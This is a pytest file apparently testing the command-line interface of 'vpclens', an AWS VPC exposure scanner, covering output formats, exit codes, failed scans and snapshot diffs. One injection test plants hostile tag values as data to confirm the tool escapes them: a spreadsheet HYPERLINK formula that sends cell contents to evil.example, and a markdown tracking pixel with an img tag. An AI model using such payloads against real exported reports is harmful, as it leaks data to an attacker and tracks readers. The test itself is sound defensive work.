"""CLI end-to-end behaviour: commands, output formats, exit codes and error messages."""
import json
import os

import pytest

from vpclens.cli import main

TEMPLATE = os.path.join(os.path.dirname(__file__), "..", "vpclens", "viewer", "template.html")


def test_findings_command_gates_on_severity(tmp_path, demo, capsys):
    snap = tmp_path / "snap.json"
    snap.write_text(json.dumps(demo))
    assert main(["findings", str(snap), "--fail-on", "critical"]) == 2
    out = capsys.readouterr().out
    assert "CRITICAL" in out and "EXPOSED-ADMIN" in out
    assert main(["findings", str(snap), "--format", "json"]) == 0


@pytest.mark.skipif(not os.path.exists(TEMPLATE), reason="viewer template not built yet")
def test_demo_command_writes_outputs(tmp_path):
    out_json, out_html = tmp_path / "r.json", tmp_path / "r.html"
    assert main(["demo", "--json-out", str(out_json), "-o", str(out_html)]) == 0
    assert json.loads(out_json.read_text())["findings"] and out_html.stat().st_size > 0


def _snap(tmp_path, data, name="snap.json"):
    p = tmp_path / name
    p.write_text(json.dumps(data))
    return str(p)


def test_json_format_respects_min_severity(tmp_path, demo, capsys):
    main(["findings", _snap(tmp_path, demo), "--format", "json", "--min-severity", "critical"])
    doc = json.loads(capsys.readouterr().out)
    fs = doc["findings"]
    assert doc["scan_status"] == "complete" and doc["contract"] == 3
    assert fs and {f["severity"] for f in fs} == {"critical"}


def test_markdown_csv_sarif_formats(tmp_path, demo, capsys):
    s = _snap(tmp_path, demo)
    main(["findings", s, "--format", "markdown", "--min-severity", "high"])
    md = capsys.readouterr().out
    assert md.startswith("## VPC Lens findings") and "| CRITICAL |" in md and "```sh" in md
    main(["findings", s, "--format", "csv"])
    assert capsys.readouterr().out.splitlines()[0].startswith("id,severity,rule_id")
    main(["findings", s, "--format", "sarif"])
    sarif = json.loads(capsys.readouterr().out)
    run = sarif["runs"][0]
    assert sarif["version"] == "2.1.0" and run["results"]
    assert all(r["partialFingerprints"]["vpclens/v1"] for r in run["results"])
    assert all("security-severity" in r["properties"] for r in run["tool"]["driver"]["rules"])


@pytest.mark.parametrize("content,needle", [
    (None, "no such file"),
    ("not json", "not valid JSON"),
    (json.dumps({"findings": [], "meta": {}}), "looks like a report JSON"),
])
def test_bad_input_is_one_line_error_not_traceback(tmp_path, capsys, content, needle):
    path = tmp_path / "x.json"
    if content is not None:
        path.write_text(content)
    assert main(["findings", str(path)]) == 1
    err = capsys.readouterr().err
    assert needle in err and "Traceback" not in err


def _failed_snapshot():
    from vpclens.collect import SNAPSHOT_FORMAT
    calls = ["describe_vpcs", "describe_subnets", "describe_security_groups", "describe_network_interfaces"]
    return {"format": SNAPSHOT_FORMAT, "ec2": {}, "meta": {"region": "us-east-1", "source": "live"},
            "errors": [{"service": "ec2", "call": c, "error": "AuthFailure: no credentials"} for c in calls]}


def test_failed_scan_never_passes_a_gate(tmp_path, capsys):
    s = _snap(tmp_path, _failed_snapshot())
    assert main(["findings", s, "--fail-on", "critical"]) == 3
    assert main(["findings", s]) == 3          # even without a gate, a failed scan is not success
    out = capsys.readouterr()
    assert "SCAN FAILED" in out.out + out.err and "grade N/A" in out.out


def test_partial_scan_gates_only_with_allow_partial(tmp_path, demo):
    demo["errors"] = [{"service": "lambda", "call": "list_functions", "error": "AccessDenied: nope"}]
    s = _snap(tmp_path, demo)
    assert main(["findings", s, "--fail-on", "critical"]) == 3
    assert main(["findings", s, "--fail-on", "critical", "--allow-partial"]) == 2


def test_diff_reports_new_and_resolved(tmp_path, demo, capsys):
    import copy
    base = copy.deepcopy(demo)
    for g in demo["ec2"]["security_groups"]:
        if g["GroupId"] == "sg-0bastion000000000":
            g["IpPermissions"] = []                                  # fix the bastion…
        if g["GroupId"] == "sg-0mon0000000000000":
            g["IpPermissions"].append({"IpProtocol": "tcp", "FromPort": 6379, "ToPort": 6379,  # …break redis
                                       "IpRanges": [{"CidrIp": "0.0.0.0/0"}], "Ipv6Ranges": [],
                                       "UserIdGroupPairs": [], "PrefixListIds": []})
    b, c = _snap(tmp_path, base, "b.json"), _snap(tmp_path, demo, "c.json")
    assert main(["diff", b, c, "--format", "json"]) == 0
    d = json.loads(capsys.readouterr().out)
    assert any(f["rule_id"] == "EXPOSED-ADMIN" and "prod-bastion" in f["title"] for f in d["resolved_findings"])
    assert any(f["rule_id"] == "SG-OPEN-LATENT" and "Redis" in f["title"] for f in d["new_findings"])
    assert "i-0b4571on1a2b3c4d5" in d["resolved_exposures"]
    assert main(["diff", b, c, "--fail-on-new", "high"]) == 2
    assert main(["diff", b, b, "--fail-on-new", "low"]) == 0


def _perm(port, cidr):
    return {"IpProtocol": "tcp", "FromPort": port, "ToPort": port, "IpRanges": [{"CidrIp": cidr}],
            "Ipv6Ranges": [], "UserIdGroupPairs": [], "PrefixListIds": []}


def _bastion_sg(snap):
    return next(g for g in snap["ec2"]["security_groups"] if g["GroupId"] == "sg-0bastion000000000")


def test_diff_catches_port_added_to_already_exposed_host(tmp_path, demo, capsys):
    import copy
    base = copy.deepcopy(demo)
    _bastion_sg(demo)["IpPermissions"].append(_perm(3389, "0.0.0.0/0"))
    b, c = _snap(tmp_path, base, "b.json"), _snap(tmp_path, demo, "c.json")
    assert main(["diff", b, c, "--fail-on-new", "critical"]) == 2
    out = capsys.readouterr().out
    assert "1 escalated" in out and "ports added: tcp/3389" in out


def test_diff_catches_source_widened_to_internet(tmp_path, demo, capsys):
    import copy
    _bastion_sg(demo)["IpPermissions"][0]["IpRanges"] = [{"CidrIp": "198.51.100.7/32"}]
    base = copy.deepcopy(demo)
    _bastion_sg(demo)["IpPermissions"][0]["IpRanges"] = [{"CidrIp": "0.0.0.0/0"}]
    b, c = _snap(tmp_path, base, "b.json"), _snap(tmp_path, demo, "c.json")
    assert main(["diff", b, c, "--format", "json"]) == 0
    d = json.loads(capsys.readouterr().out)
    esc = d["escalated_findings"]
    assert esc and esc[0]["from_severity"] == "medium" and esc[0]["to_severity"] == "critical"
    assert any("source widened: 198.51.100.7/32 → 0.0.0.0/0" in c for c in esc[0]["changes"])
    assert main(["diff", b, c, "--fail-on-new", "critical"]) == 2


def test_diff_refuses_failed_side(tmp_path, demo, capsys):
    good, bad = _snap(tmp_path, demo, "g.json"), _snap(tmp_path, _failed_snapshot(), "f.json")
    for args in (["diff", good, bad], ["diff", bad, good]):
        assert main(args) == 3
        out = capsys.readouterr()
        assert "comparison not possible" in out.err.lower() and "resolved" not in out.out.lower()


def test_csv_and_markdown_neutralise_tag_injection(tmp_path, demo, capsys):
    for i in demo["ec2"]["instances"]:
        if i["InstanceId"] == "i-0b4571on1a2b3c4d5":
            i["Tags"] = [{"Key": "Name", "Value": '=HYPERLINK("http://evil.example/?x="&A1,"click")'}]
        if i["InstanceId"] == "i-0jenk1a2b3c4d5e6f7":
            i["Tags"] = [{"Key": "Name", "Value": "```\n![p](https://evil.example/pixel.png)<img src=x>"}]
    s = _snap(tmp_path, demo)
    main(["findings", s, "--format", "csv"])
    rows = list(__import__("csv").reader(capsys.readouterr().out.splitlines()))
    cells = [c for r in rows for c in r]
    assert not any(c.startswith(("=", "+", "-", "@")) for c in cells)
    assert any(c.startswith("'=HYPERLINK") for c in cells)
    main(["findings", s, "--format", "markdown"])
    md = capsys.readouterr().out
    # outside code fences, tag text is escaped; inside, a longer fence keeps ``` from closing the block
    import re
    prose = re.sub(r"(?ms)^(`{3,})sh\n.*?^\1$", "", md)
    assert not re.search(r"(?<!\\)!(?<!\\)\[p", prose) and not re.search(r"(?<!\\)<img", prose)
    assert "\\!\\[p\\]\\(" in prose
    assert re.search(r"(?m)^````sh$", md)


def test_failed_scan_outputs_carry_status(tmp_path, capsys):
    s = _snap(tmp_path, _failed_snapshot())
    main(["findings", s, "--format", "sarif"])
    inv = json.loads(capsys.readouterr().out)["runs"][0]["invocations"][0]
    assert inv["executionSuccessful"] is False and inv["toolExecutionNotifications"][0]["level"] == "error"
    main(["findings", s, "--format", "csv"])
    assert capsys.readouterr().out.startswith("# scan failed:")
    main(["findings", s, "--format", "json"])
    assert json.loads(capsys.readouterr().out)["scan_status"] == "failed"
    main(["findings", s, "--format", "markdown"])
    assert "not that the account is clean" in capsys.readouterr().out


def test_sarif_rules_are_generic_and_split_by_severity(tmp_path, demo, capsys):
    main(["findings", _snap(tmp_path, demo), "--format", "sarif", "--min-severity", "info"])
    run = json.loads(capsys.readouterr().out)["runs"][0]
    ids = [r["id"] for r in run["tool"]["driver"]["rules"]]
    assert "IMDSV1/high" in ids and "IMDSV1/medium" in ids
    assert all("prod-" not in r["shortDescription"]["text"] for r in run["tool"]["driver"]["rules"])
    names = {loc["name"] for r in run["results"] for loc in r["locations"][0]["logicalLocations"]}
    assert "prod-bastion-sg" in names and "prod-bastion" in names
